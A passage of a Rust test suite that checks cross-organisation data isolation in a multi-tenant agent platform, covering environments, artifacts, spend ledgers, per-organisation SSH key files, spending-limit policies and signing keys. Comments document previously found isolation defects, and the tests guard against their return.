            // next door" is the sentence a failure here should produce.
            .bind(format!("echo {name}"))
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));
        }
        w.a.plant("environment", "env_here");
        w.b.plant("environment", NEXT_DOOR_ENVIRONMENT);

        // One repository, next door only. `environment_repos` has no surface
        // of its own and needs none: nothing reads it except through the
        // environment it hangs off, and this is what makes that claim
        // falsifiable rather than merely stated.
        sqlx::query(
            "INSERT INTO environment_repos (environment_id, position, repo_id, org_id)
             VALUES ($1, 0, $2, $3)",
        )
        .bind(NEXT_DOOR_ENVIRONMENT)
        .bind(w.b.id("repo"))
        .bind(w.b.org.as_str())
        .execute(w.b.db.pool())
        .await
        .unwrap_or_else(|e| panic!("planting the repository next door's environment brings: {e}"));

        // And next door's project points at it, so the `projects` count on
        // the row has something to leak and `deselect` has something to
        // clear. Written by hand because `Environments::select` would
        // rightly refuse: this is the organisation next door's own act, done
        // where no request can do it, which is what the rest of this fixture
        // does too.
        sqlx::query("UPDATE projects SET environment_id = $1 WHERE id = $2")
            .bind(NEXT_DOOR_ENVIRONMENT)
            .bind(w.b.id("project"))
            .execute(&w.a.db.pool().unguarded())
            .await
            .expect("next door's project points at next door's environment");
    }

    rows { "environments" => 1, "environment_repos" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "environments::visible — the list behind the Environments screen",
            w.environments
                .visible(w.a.id("admin"))
                .await
                .map(|all| all.into_iter().map(|e| e.id.to_string()).collect::<Vec<_>>()),
            &[w.b.id("environment")],
        );
        w.nothing(
            "environments::one — one environment by id",
            w.environments.one(w.a.id("admin"), w.b.id("environment")).await,
        );
        w.nothing(
            "environments::one_to_change — the read every write takes",
            w.environments
                .one_to_change(w.a.id("admin"), w.b.id("environment"))
                .await,
        );
        w.denied(
            "environments::set_repos — replacing what another organisation's environment brings",
            w.environments
                .set_repos(w.a.id("admin"), w.b.id("environment"), &[])
                .await,
        );
        w.denied(
            "environments::select — pointing another organisation's project at its environment",
            w.environments
                .select(w.a.id("admin"), w.b.id("project"), w.b.id("environment"))
                .await,
        );
        w.denied(
            "environments::deselect — taking another organisation's project off its environment",
            w.environments.deselect(w.a.id("admin"), w.b.id("project")).await,
        );
        w.denied(
            "environments::delete — a DELETE the predicate was the whole of",
            w.environments
                .delete(&w.vault, w.a.id("admin"), w.b.id("environment"))
                .await,
        );
        // Refused is not the same as ineffective: the row is still there, and
        // so is the repository hanging off it.
        w.denied(
            "environments::delete — the environment next door still exists",
            sqlx::query_scalar::<_, bool>(
                "SELECT NOT EXISTS (SELECT 1 FROM environments WHERE id = $1)",
            )
            .bind(w.b.id("environment"))
            .fetch_one(&w.a.db.pool().unguarded())
            .await
            .map_err(anyhow::Error::from),
        );
        w.denied(
            "environments::set_repos — the repository next door's environment brings is still there",
            sqlx::query_scalar::<_, bool>(
                "SELECT NOT EXISTS (SELECT 1 FROM environment_repos WHERE environment_id = $1)",
            )
            .bind(w.b.id("environment"))
            .fetch_one(&w.a.db.pool().unguarded())
            .await
            .map_err(anyhow::Error::from),
        );
        // And the pointer. `deselect` names no environment, so a missing
        // filter on it is a project next door quietly starting with nothing.
        w.denied(
            "environments::deselect — next door's project still points at its environment",
            sqlx::query_scalar::<_, bool>(
                "SELECT environment_id IS NULL FROM projects WHERE id = $1",
            )
            .bind(w.b.id("project"))
            .fetch_one(&w.a.db.pool().unguarded())
            .await
            .map_err(anyhow::Error::from),
        );
    }
}

/// `artifacts` — a page an agent published, and the two writes against one.
artifacts {
    plants(w) {
        for (tenant, id, title, slug) in [
            (&w.a, "ar_here", "Pricing", "pricing"),
            (&w.b, NEXT_DOOR_ARTIFACT, NEXT_DOOR_PAGE, "next_door_page"),
        ] {
            sqlx::query(
                "INSERT INTO artifacts
                     (id, org_id, owner_id, title, slug, path, created_by, from_project_id)
                 SELECT $1, $2, p.id, $3, $5, ('u.' || p.slug || '.' || $5)::ltree, p.id, $6
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(title)
            .bind(ADMIN)
            .bind(slug)
            // Filed into that organisation's project, so that
            // `db::artifacts_in_project` has something to answer with. Left
            // NULL it answered nothing for everybody and the assertion below
            // could not fail.
            .bind(tenant.id("project"))
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));
        }
        w.a.plant("artifact", "ar_here");
        w.b.plant("artifact", NEXT_DOOR_ARTIFACT);
    }

    rows { "artifacts" => 1 }

    refuses(w) {
        let theirs = ArtifactId::from_stored(w.b.id("artifact").to_string());
        w.none_of_theirs(
            "db::artifacts_of — the list behind the Artifacts screen",
            w.a.db
                .artifacts_of(w.a.id("admin"))
                .await
                .map(|all| all.into_iter().map(|a| a.id).collect::<Vec<_>>()),
            &[w.b.id("artifact")],
        );
        w.nothing(
            "db::artifact_of — one page by id",
            w.a.db.artifact_of(w.a.id("admin"), &theirs).await,
        );
        w.nothing(
            "db::artifact_of_any — the same, tombstones included",
            w.a.db.artifact_of_any(w.a.id("admin"), &theirs).await,
        );
        w.none_of_theirs(
            "db::artifacts_in_project — the pages a project's workspaces made",
            w.a.db
                .artifacts_in_project(w.a.id("admin"), w.b.id("project"))
                .await
                .map(|all| all.into_iter().map(|a| a.id).collect::<Vec<_>>()),
            &[w.b.id("artifact")],
        );
        w.denied(
            "db::rename_artifact — giving their page this organisation's title",
            w.a.db
                .rename_artifact(w.a.id("admin"), &theirs, "renamed by the wrong organisation")
                .await,
        );
        w.denied(
            "db::delete_artifact — tombstoning their page",
            w.a.db.delete_artifact(w.a.id("admin"), &theirs).await,
        );
        // And the row, unscoped, because a write that reports failure having
        // landed is a different defect.
        w.none_of_theirs(
            "db::rename_artifact — the title next door still reads as theirs",
            sqlx::query_scalar::<_, String>("SELECT title FROM artifacts WHERE id = $1")
                .bind(w.b.id("artifact"))
                .fetch_all(w.a.db.pool())
                .await
                .map_err(anyhow::Error::from),
            &["renamed by the wrong organisation"],
        );
    }
}

// ── the ledger, which asks the question the other way ─────────────────

/// `consumption_events` — what a period of work cost.
///
/// **The one surface that does not read through `filed_where`.** A fact table
/// cannot re-resolve a person's reach per row — grouping a year of these took
/// 2.0 s that way and 29 ms with the reach resolved once — so `access::
/// reachable`/`filed_within` ask the identical question in a `WITH`, and
/// `db::consumption_*` is the only caller. It resolved the same slugs and so
/// collided the same way, and nothing else in these queries names an
/// organisation.
spend {
    plants(w) {
        // Filed under the administrator next door, which is the path this
        // organisation's administrator also files under.
        sqlx::query(
            "INSERT INTO consumption_events
                 (org_id, occurred_at, path, workspace_id, session_id, turn_id, agent, model,
                  input_tokens, output_tokens)
             SELECT $1, now(), ('u.' || p.slug)::ltree, $2, $2, $3, 'ClaudeCode', 'opus',
                    1000, 2000
               FROM principals p
              WHERE p.org_id = $1 AND p.slug = $4",
        )
        .bind(w.b.org.as_str())
        .bind(w.b.id("session"))
        .bind("turn_next_door")
        .bind(ADMIN)
        .execute(w.b.db.pool())
        .await
        .expect("a turn next door");
    }

    rows { "consumption_events" => 1 }

    refuses(w) {
        let slice = crate::db::Slice {
            from: chrono::Utc::now() - chrono::Duration::days(1),
            to: chrono::Utc::now() + chrono::Duration::days(1),
            person: None,
            team: None,
            find: None,
            within: None,
        };
        // This organisation has spent nothing, so any row in its total is one
        // of theirs. The fixture audit is what makes that a fact rather than
        // an assumption: it counts the planted row next door, unscoped,
        // before this runs.
        let totals = w.a.db.consumption_totals(w.a.id("admin"), &slice).await;
        w.denied(
            "db::consumption_totals — turns counted from the organisation next door",
            totals.map(|t| t.rows > 0),
        );
        // Grouped by workspace, because the fixture's workspace id next door
        // *is* its session id — see `Tenant::workspace` — so a group keyed
        // with it is one of their conversations named on this organisation's
        // Spend screen.
        w.none_of_theirs(
            "db::consumption_groups — the ledger, grouped",
            w.a.db
                .consumption_groups(
                    w.a.id("admin"),
                    &slice,
                    crate::db::Ledger {
                        by: crate::db::Dimension::Workspace,
                        sort: crate::db::Sort::Tokens,
                        direction: crate::db::Direction::Desc,
                        limit: 50,
                        offset: 0,
                    },
                    None,
                )
                .await
                .map(|(groups, _, _)| groups
                    .into_iter()
                    .map(|g| g.key.unwrap_or_default())
                    .collect::<Vec<_>>()),
            &[w.b.id("session")],
        );
    }
}

// ── what is not a query at all ────────────────────────────────────────

/// The ssh identity, and the file it is written to.
///
/// **This is the one that is not a `WHERE` clause.** B5 found `materialise`
/// writing every organisation's private key to one fixed `/dev/shm` path, so
/// two tenants dialling at the same moment raced and ssh could be handed the
/// wrong key — a leak no query test could have seen, because there was no
/// query. So this asserts about the bytes *after* they have been written out
/// for another process to read, which is the only control in this programme
/// that does.
ssh_identity {
    plants(w) {
        for tenant in [&w.a, &w.b] {
            crate::sshkey::ensure(&w.vault, &tenant.org)
                .await
                .expect("an ssh key");
        }
    }

    rows { "secrets" => 3 }

    refuses(w) {
        let ours = crate::sshkey::public(&w.vault, &w.a.org).await.unwrap().unwrap();
        let theirs = crate::sshkey::public(&w.vault, &w.b.org).await.unwrap().unwrap();
        w.differs("sshkey::public — the fingerprint", ours.fingerprint, theirs.fingerprint);

        let ours = crate::sshkey::private(&w.vault, &w.a.org, "the suite asking").await.unwrap().unwrap();
        let theirs = crate::sshkey::private(&w.vault, &w.b.org, "the suite asking").await.unwrap().unwrap();
        w.differs("sshkey::private — the key itself", ours.to_string(), theirs.to_string());

        // And on disk. One home, two organisations — the shape a control
        // plane actually has.
        let home = tempfile::tempdir().expect("somewhere to write");
        let ours = crate::sshkey::materialise(&w.vault, &w.a.org, home.path(), "the suite asking")
            .await
            .expect("a key file");
        let next_door = crate::sshkey::materialise(&w.vault, &w.b.org, home.path(), "the suite asking")
            .await
            .expect("a key file next door");
        w.differs("sshkey::materialise — the path ssh is handed", ours.clone(), next_door.clone());

        // The bytes, after the second organisation wrote its own. This is
        // the assertion the fixed path failed: `materialise` ran for both,
        // the second overwrote the first, and ssh dialling as this
        // organisation then offered the key next door.
        let written = std::fs::read_to_string(&ours).expect("reading back the key");
        let theirs = crate::sshkey::private(&w.vault, &w.b.org, "the suite asking").await.unwrap().unwrap();
        w.differs(
            "sshkey::materialise — the bytes at this organisation's path",
            written,
            theirs.to_string(),
        );
    }
}

/// `workspace_limit_policies` — which plans a workspace's work may be charged
/// to.
///
/// **The boundary itself, so reaching across one is the whole question.** A
/// selection names the subscriptions somebody's agents may spend, and the
/// policy is what every start, pin, switch and credential issuance is checked
/// against — so a read that crossed an organisation would be this
/// installation deciding one tenant's spending with another tenant's answer.
///
/// Planted at a workspace next door that this organisation also has a
/// workspace at, because the two `w_here` / `w_next_door` rows `work` writes
/// sit at an identical path. A query that lost its organisation would find
/// both and return whichever the planner handed back.
limit_policy {
    plants(w) {
        sqlx::query(
            "INSERT INTO workspace_limit_policies (workspace_id, org_id, mode, selection)
             VALUES ($1, $2, 'manual', jsonb_build_array($3::text))",
        )
        .bind(w.b.id("same-path-workspace"))
        .bind(w.b.org.as_str())
        .bind(NEXT_DOOR_ACCOUNT)
        .execute(w.b.db.pool())
        .await
        .expect("a limit policy next door");
    }

    rows { "workspace_limit_policies" => 1 }

    refuses(w) {
        let theirs = w.b.id("same-path-workspace").to_string();
        w.nothing(
            "limits::readable — the policy behind the workspace's limit setting",
            w.limits.readable(w.a.id("admin"), &theirs).await,
        );
        // The write half, which is where the cross-organisation defect was.
        w.nothing(
            "limits::change — ticking a plan on the workspace next door",
            w.limits
                .change(
                    w.a.id("admin"),
                    &theirs,
                    &crate::limits::PolicyEdit {
                        mode: Some(crate::limits::Mode::Smart),
                        ..Default::default()
                    },
                )
                .await,
        );
        w.nothing(
            "limits::resume — turning switching back on next door",
            w.limits.resume(w.a.id("admin"), &theirs).await,
        );
        // And the unscoped read the switcher itself takes. It asks no
        // person — it runs with nobody at the keyboard — so the organisation
        // is the only thing between it and their selection.
        w.denied(
            "limits::of_workspace — what the automatic switcher reads",
            w.limits
                .of_workspace(&theirs)
                .await
                .map(|p| !p.selection.is_empty()),
        );
    }
}

/// `workspace_limit_selections` — the saved named sets of plans.
///
/// **Its own block rather than a line in the one above**, because the defect
/// the security review reproduced was here and nowhere else: the upsert
/// matched on a globally unique id and checked neither workspace nor
/// organisation, so knowing an id was enough to rewrite another tenant's
/// saved set in place. The policy read above would not have caught it — the
/// write landed next door and left this organisation's own rows alone.
limit_selections {
    plants(w) {
        sqlx::query(
            "INSERT INTO workspace_limit_selections
                 (id, workspace_id, org_id, name, account_ids)
             VALUES ($1, $2, $3, 'Acme', jsonb_build_array($4::text))",
        )
        .bind(NEXT_DOOR_SELECTION)
        .bind(w.b.id("same-path-workspace"))
        .bind(w.b.org.as_str())
        .bind(NEXT_DOOR_ACCOUNT)
        .execute(w.b.db.pool())
        .await
        .expect("a saved selection next door");
        w.b.plant("saved-selection", NEXT_DOOR_SELECTION);
    }

    rows { "workspace_limit_selections" => 1 }

    refuses(w) {
        // Their id, supplied to a workspace of ours. The id is the whole
        // attack: it is the one thing the old upsert matched on.
        w.refused(
            "limits::change — their saved-selection id, written from a workspace of ours",
            w.limits
                .change(
                    w.a.id("admin"),
                    "w_here",
                    &crate::limits::PolicyEdit {
                        selections: Some(vec![crate::limits::SavedSelection {
                            id: Some(w.b.id("saved-selection").to_string()),
                            name: Some("Taken".into()),
                            account_ids: vec![],
                        }]),
                        ..Default::default()
                    },
                )
                .await,
        );
        // And theirs is exactly as they left it, which the refusal alone
        // would not show: a write can be reported as refused and still have
        // landed.
        w.differs(
            "the saved selection next door kept its name",
            w.rows_next_door("workspace_limit_selections", "name")
                .await
                .join(","),
            "Taken".to_string(),
        );
    }
}

/// `user_limit_defaults` — what somebody's *next* workspace starts on.
///
/// **Keyed per person, not per workspace**, which makes its isolation
/// question a different one: there is no path to file it under and no
/// `filed_where` to paste, so the organisation on the row is the only thing
/// separating two tenants. A person belongs to one organisation, so a read
/// that lost its scope would answer this organisation's new-workspace bar
/// with a remembered selection naming another tenant's subscriptions — and
/// `ensure` would then seed a real workspace from it.
///
/// There is no colliding id to plant here. Two organisations cannot share a
/// `user_id`, so the pairing is this organisation asking for *their* person,
/// which is the only shape the mistake can take.
limit_defaults {
    plants(w) {
        sqlx::query(
            "INSERT INTO user_limit_defaults (user_id, org_id, mode, selection)
             VALUES ($1, $2, 'manual', jsonb_build_array($3::text))",
        )
        .bind(w.b.id("admin"))
        .bind(w.b.org.as_str())
        .bind(NEXT_DOOR_ACCOUNT)
        .execute(w.b.db.pool())
        .await
        .expect("a remembered default next door");
    }

    rows { "user_limit_defaults" => 1 }

    refuses(w) {
        w.nothing(
            "limits::default_for — what the person next door last chose",
            w.limits.default_for(w.b.id("admin")).await,
        );
        // And the seed a new workspace would actually be given, which is the
        // one that reaches a running agent: with no answer of their own it
        // must fall back to what *this* organisation can spend, never theirs.
        w.none_of_theirs(
            "limits::seed_for — what a workspace created now would start on",
            w.limits
                .seed_for(w.b.id("admin"), &[])
                .await
                .map(|p| p.selection),
            &[NEXT_DOOR_ACCOUNT],
        );
    }
}

/// The preview, artifact and poster signing keys.
///
/// No query here either: a preview is reached at
/// `<session>-<port>-<signature>.<domain>` and the hostname *is* the
/// credential. One key for the process meant one leak reached every
/// customer's previews. B6 scoped the derivation; this asks the same
/// question of the suite's two real organisations and one shared vault.
signing_keys {
    plants(_w) {}

    rows {}

    refuses(w) {
        let ours = crate::preview::Names::for_org(&w.vault, &w.a.org, "localhost");
        let theirs = crate::preview::Names::for_org(&w.vault, &w.b.org, "localhost");

        let preview = crate::preview::Preview { session: w.b.session(), port: 3000 };
        let artifact = ArtifactId::from_stored(NEXT_DOOR_ARTIFACT.to_string());

        w.nothing(
            "preview::Names::resolve — the preview hostname next door signed",
            Ok(ours.resolve(&theirs.host(&preview))),
        );
        w.nothing(
            "preview::Names::resolve — the artifact hostname next door signed",
            Ok(ours.resolve(&theirs.artifact_host(&artifact))),
        );
        w.nothing(
            "preview::Names::poster_of — the poster path next door signed",
            Ok(ours.poster_of(&theirs.poster_path(&artifact))),
        );
        w.differs(
            "vault::derive — the key behind all three",
            w.vault.derive(&w.a.org, "preview-hostname-v1"),
            w.vault.derive(&w.b.org, "preview-hostname-v1"),
        );
    }
}

}

// ── what the blocks above reach for ───────────────────────────────────

/// The address both organisations have an outstanding invitation for, so that
/// `invitations_outstanding`'s `(org_id, lower(email))` is the only thing
/// telling the two rows apart. See the `invitations` block.
pub(super) const SHARED_INVITEE: &str = "joiner@both.test";
/// And an address only the organisation next door is waiting for.
pub(super) const NEXT_DOOR_INVITEE: &str = "joiner@next-door.test";

/// An account that exists and has not proven its address.
///
/// `Invitations::invite` takes what the caller found for the address rather
/// than looking it up, so that `api::invitations` can make the account and
/// keep the password it mints. Here it is built directly: what these blocks
/// are about is the `WHERE org_id = $1` in four statements, and an account
/// row would add nothing to that.
///
/// **Unproven on purpose.** A proven address completes the invitation in the
/// same transaction, and a completed invitation is not outstanding — so a
/// fixture that proved one would leave every assertion below asking about an
/// empty table, which is the failure `World::audit` exists to catch.
fn waiting(id: &str) -> crate::invitations::Account {
    crate::invitations::Account {
        id: id.to_string(),
        username: id.to_string(),
        email_proven: false,
        made_now: false,
    }
}

/// A username only the organisation next door has.
pub(super) const SOLO: &str = "solo";
/// A settings key, a secret name and a skill name only it has.
pub(super) const NEXT_DOOR_ONLY: &str = "next-door-only";
pub(super) const NEXT_DOOR_SKILL: &str = "Next door's own";
/// A profile, a team, a project and a page only the organisation next door has.
pub(super) const NEXT_DOOR_PROFILE: &str = "Next door's reviewer";
pub(super) const NEXT_DOOR_TEAM: &str = "Next door's delivery";
pub(super) const NEXT_DOOR_PROJECT: &str = "Next door's ledger";
pub(super) const NEXT_DOOR_ENV: &str = "Next door's staging";
pub(super) const NEXT_DOOR_PAGE: &str = "Next door's pricing";
/// The address both organisations have a connector at, so that the key a
/// credential is filed under collides. See the `connectors` block.
pub(super) const SHARED_CONNECTOR: &str = "https://mcp.slack.com/mcp";
/// And a server only the organisation next door has.
pub(super) const NEXT_DOOR_SERVER: &str = "Next door's own server";
pub(super) const NEXT_DOOR_CONNECTOR: &str = "https://mcp.next-door.test/mcp";
/// A machine next door that has been retired, so `db::retired_hosts` has
/// something to answer with. See the `machines` block.
pub(super) const NEXT_DOOR_RETIRED: &str = "fire-03";
pub(super) const NEXT_DOOR_MACHINE: &str = "fire-02";
/// One machine next door per route into `filed_where` that is not the path.
pub(super) const DIRECTORY_MACHINE: &str = "fire-04";
pub(super) const NAMED_MACHINE: &str = "fire-05";
pub(super) const TEAM_MACHINE: &str = "fire-06";
/// A team both organisations have, so that `t/reviewers` means one thing here
/// and another next door.
pub(super) const REVIEWERS: &str = "Reviewers";
pub(super) const NEXT_DOOR_ACCOUNT: &str = "aa_next_door";
/// The saved selection next door, whose id is the whole of the attack the
/// `limit_selections` block is about.
pub(super) const NEXT_DOOR_SELECTION: &str = "sel_next_door";
pub(super) const NEXT_DOOR_ARTIFACT: &str = "ar_next_door";
pub(super) const NEXT_DOOR_ENVIRONMENT: &str = "env_next_door";
/// A key belonging to the deployment rather than to anybody in it.
pub(super) const DEPLOYMENT_KEY: &str = "telemetry-enabled";
/// Long enough to pass `check_password`, so that what refuses the write is
/// the organisation and not the length.
pub(super) const INTRUDERS_PASSWORD: &str = "a-password-from-the-wrong-organisation";
/// The path both organisations file a workspace at.
pub(super) const COLLIDING_PATH: &str = "u.admin.shared_ledger";
/// One remote connected in both organisations, at the identical path — the
/// sharpest collision `repos_org_id_remote_path_key` allows. See
/// `repositories`.
pub(super) const COLLIDING_REPO: &str = "acme/payments";
pub(super) const COLLIDING_REMOTE: &str = "git@github.com:acme/payments.git";
/// And one only the organisation next door has connected. Its id is written
/// out because the row is, so that the assertions can name it.
pub(super) const NEXT_DOOR_REPO: &str = "nextdoor/ledger";
pub(super) const NEXT_DOOR_REMOTE: &str = "git@github.com:nextdoor/ledger.git";
pub(super) const NEXT_DOOR_REPO_ID: &str = "r_next_door";
/// The **slug** both organisations offboard somebody under, and what each of
/// their kevins owns. Both file at `u.kevin`, which was the whole of what
/// the unscoped delete matched — see `offboarding`.
///
/// Two names and one slug, for [`ADMIN`]'s reason: `users_by_username` is
/// unique across the installation, so the two people cannot both be called
/// `kevin`, while `principals_by_slug` is `(org_id, slug)`, so they can
/// both be filed at `u.kevin`. The second is the collision this surface is
/// about.
pub(super) const KEVIN: &str = "kevin";
pub(super) const KEVIN_NEXT_DOOR: &str = "kevin.next-door";
pub(super) const KEVINS_MACHINE: &str = "kevins-laptop";
pub(super) const KEVINS_SESSION: &str = "Kevin's run";

/// A session, its workspace and its machine, as a launch makes them.
async fn a_session(db: &Db, owner: &str, host: &str, called: &str) -> String {
    let id = SessionId::new();
    db.insert_session(
        &id,
        &HostId::from_stored(host.to_string()),
        owner,
        Some("acme/web"),
        called,
        "do it",
        Some("ledger"),
        Some("main"),
        "ClaudeCode",
        WorkspaceSize::Medium,
        ft_core::Share::Equal,
        &[],
        Some(called),
    )
    .await
    .unwrap_or_else(|e| panic!("starting a session called {called}: {e}"));
    id.as_str().to_string()
}

/// `kevin`'s machine and the session on it, in one organisation.
///
/// The three rows the unscoped `hosts` delete reached, in the order the
/// cascade goes: the machine, the workspace and session on it, and a line of
/// the transcript under that session. Returns the machine and the session, so
/// the `offboarding` block can name both by id afterwards.
async fn kevins_things(tenant: &Tenant) -> (String, String) {
    let host = tenant
        .db
        .ensure_test_host(KEVINS_MACHINE, tenant.id("kevin"))
        .await
        .unwrap_or_else(|e| panic!("a machine of kevin's in {}: {e}", tenant.org));
    let host = host.id.as_str().to_string();
    let session = a_session(&tenant.db, tenant.id("kevin"), &host, KEVINS_SESSION).await;
    tenant
        .db
        .record_agent_line(
            &SessionId::from_stored(session.clone()),
            1,
            "what kevin's agent said",
        )
        .await
        .unwrap_or_else(|e| panic!("a line of kevin's transcript in {}: {e}", tenant.org));
    (host, session)
}

/// Something for a session to have said.
fn an_event() -> ft_core::EventKind {
    ft_core::EventKind::StatusChanged {
        status: ft_core::SessionStatus::Working,
        note: None,
    }
}

/// **The arrangement none of the surfaces above can express: one person in
/// two organisations.**
///
/// Every surface in this file asks *can A reach B's rows*, and every person in
/// them belongs to **one** organisation. That is why all of them were green
/// over two cross-tenant leaks in `access::filed_where`, and the diagnosis is
/// worth stating as a table because it explains all of them at once:
///
/// | | `the_other_three_routes` has | the leak needs |
/// |---|---|---|
/// | the row | next door (B) | **in the acting organisation (A)** |
/// | the team / directory | here (A) | **next door (B)** |
/// | the person | in **one** organisation | in **both** |
///
/// The collisions were already planted — a team of one name in each
/// organisation, and `d.shared` in each. The *direction* was reversed, and the
/// person could not be in both organisations, so the leaking arrangement was
/// **unconstructible**. A fixture that reproduces production's accidental
/// symmetry cannot see code that depends on it.
///
/// So this plants the mirror: two people, each a member of both
/// organisations, each belonging to one organisation's `Eng` team and holding
/// one organisation's `Backend` grant — and rows in **both** organisations
/// that name `t/eng` and sit under `d.backend`.
///
/// **Asserted in both directions**, because the leak is not directional and
/// checking one is a smaller version of the mistake being fixed.
///
/// **And both controls carried across**, or a refactor that stopped the
/// clauses matching anything would turn every assertion here green: each
/// person *does* reach the rows of the organisation their team and grant are
/// actually in. Without that half the negatives are vacuous — see
/// `docs/org-scoping.md`, "A negative assertion needs bait".
///
/// Policies off, like every other test in this file, and for the reason that
/// document records under "Where a test runs decides whether it can fail":
/// with them on, the `org_isolation` policy on `principals` and `directories`
/// hides the other organisation's rows before a clause can match them, so a
/// wrong clause is invisible. Measured — the same unpinned clause answers
/// nothing guarded and leaks unguarded.
#[tokio::test]
async fn somebody_in_two_organisations_reaches_each_through_its_own_names() {
    let w = World::without_the_policies().await;
    let plain = w.a.db.pool().unguarded();

    // Two people, each in both organisations.
    let mut made = Vec::new();
    for (name, home) in [("duala", &w.a), ("dualb", &w.b)] {
        let (who, _) = w
            .accounts
            .create_user(
                &home.org,
                name,
                &format!("{name}@westlabs.com"),
                "member",
                crate::billing::seats::Allowance::Unlimited,
            )
            .await
            .unwrap_or_else(|e| panic!("{name}: {e:#}"));
        // The other organisation: the identity first, then the membership.
        // **The same two statements, in the same order, as
        // `invitations::seat`** — copied rather than called because `seat`
        // wants an invitation to mark accepted and this fixture is about what
        // the predicate does afterwards. `an_organisation_you_can_use` is
        // the one that walks the supported path end to end.
        let other = if home.org.as_str() == w.a.org.as_str() {
            &w.b
        } else {
            &w.a
        };
        crate::access::Access::provision_principal_on(
            &mut plain.acquire().await.unwrap(),
            &ft_core::OrgId::from_stored(other.org.as_str().to_string()),
            crate::access::Whose::PersonAlsoIn(&who.id),
            name,
        )
        .await
        .unwrap_or_else(|e| panic!("{name}'s identity next door: {e:#}"));
        sqlx::query(
            "INSERT INTO memberships (user_id, org_id, role) VALUES ($1, $2, 'member')
             ON CONFLICT (user_id, org_id) DO NOTHING",
        )
        .bind(who.id.as_str())
        .bind(other.org.as_str())
        .execute(&plain)
        .await
        .unwrap_or_else(|e| panic!("{name}'s membership next door: {e:#}"));
        made.push(who.id);
    }
    let (duala, dualb) = (made[0].clone(), made[1].clone());

    // A team and a directory of the **same name** in each organisation, with
    // one person in each organisation's pair. The names colliding is the
    // whole point: `principals_by_slug` and `directories_by_slug` are both
    // `(org_id, slug)`, so `t/eng` and `d.backend` mean a different thing in
    // each and the predicate has to tell them apart.
    let mut rows: Vec<(String, String)> = Vec::new();
    for (side, tenant, who) in [("a", &w.a, &duala), ("b", &w.b, &dualb)] {
        let team = w
            .access
            .create_team(&tenant.org, "Eng")
            .await
            .unwrap_or_else(|e| panic!("a team in {}: {e:#}", tenant.org));
        // Read off `principals`, which is where a team's slug lives and
        // what clause 4 joins — rather than off the returned struct, which
        // does not carry one.
        let team_slug: String = sqlx::query_scalar("SELECT slug FROM principals WHERE id = $1")
            .bind(team.id.as_str())
            .fetch_one(&plain)
            .await
            .expect("the team's slug");
        assert_eq!(
            team_slug, "eng",
            "both organisations' team has to slug the same or `t/eng` is not \
             one key written by two organisations"
        );
        w.access
            .add_member(team.id.as_str(), who.as_str())
            .await
            .expect("joining it");
        let dir = w
            .access
            .create_directory(&tenant.org, "Backend", &tenant.admin(), &[])
            .await
            .unwrap_or_else(|e| panic!("a directory in {}: {e:#}", tenant.org));
        assert_eq!(
            dir.slug, "backend",
            "both organisations' directory has to slug the same or there is \
             no collision to tell apart"
        );
        // The subject of a grant is a **principal**, and in the person's own
        // organisation that is still their account id — `20261215120000`
        // backfilled `user_id = id` for every principal that existed. Which
        // is the point: the grant is written the way the product writes it.
        w.access
            .set_grant(
                dir.id.as_str(),
                crate::access::SubjectKind::Person,
                who.as_str(),
                Level::Viewer,
                &tenant.admin(),
            )
            .await
            .unwrap_or_else(|e| panic!("a grant in {}: {e:#}", tenant.org));

        // One row reachable only by the team clause, one only by the
        // directory clause.
        for (suffix, path, perms) in [
            // Under the **administrator's** root, not theirs: clause 1 must
            // not be what answers, or the team clause is never consulted and
            // removing its pin would leave this green. Both administrators
            // slug `admin` — the `users` surface above asserts it.
            ("team", format!("u.{ADMIN}.x"), r#"{"t/eng": "writer"}"#),
            ("dir", format!("d.{}.y", dir.slug), "{}"),
        ] {
            let name = format!("dual-{side}-{suffix}");
            let host = tenant
                .db
                .ensure_test_host(&name, tenant.id("admin"))
                .await
                .expect("a machine");
            sqlx::query("UPDATE hosts SET path = $2::ltree, extra_perms = $3::jsonb WHERE id = $1")
                .bind(host.id.as_str())
                .bind(&path)
                .bind(perms)
                .execute(&plain)
                .await
                .unwrap_or_else(|e| panic!("filing {name} at {path}: {e}"));
            rows.push((tenant.org.as_str().to_string(), name));
        }
    }

    let seen = |tenant: &Tenant, who: String| {
        let db = tenant.db.clone();
        async move {
            db.hosts_for(&who, Level::Viewer)
                .await
                .expect("the machines they may see")
                .into_iter()
                .map(|h| h.name)
                .collect::<Vec<_>>()
        }
    };
    let named = |org: &str| -> Vec<String> {
        let found: Vec<String> = rows
            .iter()
            .filter(|(o, _)| o == org)
            .map(|(_, n)| n.clone())
            .collect();
        // Refuses to assert about nothing: an empty list here would make
        // every loop body below a no-op and the whole test vacuous.
        assert_eq!(found.len(), 2, "two machines were filed in {org}");
        found
    };

    // ── both directions, and both controls ─────────────────────────────
    for (who, mine, theirs, label) in [
        (&duala, &w.a, &w.b, "duala, whose team and grant are A's"),
        (&dualb, &w.b, &w.a, "dualb, whose team and grant are B's"),
    ] {
        // **The control.** They reach the rows of the organisation their team
        // and grant are actually in — so the negative below is about the
        // organisation and not about a predicate that matches nothing.
        let ours = seen(mine, who.as_str().to_string()).await;
        for name in named(mine.org.as_str()) {
            assert!(
                ours.contains(&name),
                "{label}: the control failed — they do not reach {name}, which \
                 is in the organisation their own team and grant are in, so \
                 every assertion below would pass against a predicate that \
                 matches nothing: {ours:?}"
            );
        }

        // **The leak.** Acting next door, their *other* organisation's `t/eng`
        // and `d.backend` must reach nothing — the two names are that
        // organisation's, not theirs.
        let next_door = seen(theirs, who.as_str().to_string()).await;
        for name in named(theirs.org.as_str()) {
            assert!(
                !next_door.contains(&name),
                "{label}: acting in {} they reached {name} through a team or a \
                 directory that belongs to {}. Both organisations have an \
                 `Eng` and a `Backend`, so the names match and only the \
                 organisation tells them apart: {next_door:?}",
                theirs.org,
                mine.org
            );
        }
    }
}

#[cfg(test)]
mod coverage {
    use super::*;

    /// Every surface declared above runs, and the fixture audits a row for
    /// each one that claims to plant any.
    ///
    /// Cheap, and it is the only thing holding the list in the pull request
    /// to the list that executes: a surface commented out stops being
    /// counted here as well.
    #[test]
    fn the_suite_covers_what_it_says_it_does() {
        assert_eq!(
            COVERED.len(),
            EVERY_ROW.len(),
            "every surface registers its rows, even when there are none"
        );
        assert!(
            COVERED.len() >= 20,
